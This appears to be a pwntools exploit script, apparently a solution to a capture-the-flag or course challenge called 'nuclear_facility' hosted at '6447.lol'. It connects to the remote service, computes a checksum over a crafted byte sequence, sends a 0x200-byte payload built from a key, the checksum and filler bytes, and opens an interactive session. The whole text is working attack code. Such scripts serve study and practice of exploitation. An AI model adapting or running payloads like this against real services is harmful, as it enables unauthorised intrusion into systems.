from pwn import *

host = "6447.lol"
port = "5002"
local = "./nuclear_facility"
from pwn import *

p = remote(host, port)
# p = process(local)

p.sendline(b'U')
key = b'FW12'
expect = b'\x33\x00'
expect += b'\x38\x00'
expect += b'\x36' * 29
expect += b'\x35\x00'
print(sum(expect))

total_count = b'\x33'
total_count += b'\x38'
total_count += b'\x36' * 29
total_count += b'\x35'
print(list(total_count))
sum_value = sum(total_count) % 256

print(sum_value)
print(sum_value.to_bytes(2, 'little'))
result = sum_value.to_bytes(2, 'little').ljust(2, b'\x00')


print(list(result))
input_len = len(key) + len(result) + len(expect)
payload = key + result + expect + b'\x00' * (0x200 - input_len)
p.send(payload)
# pause()
p.sendline(b'E')
p.interactive()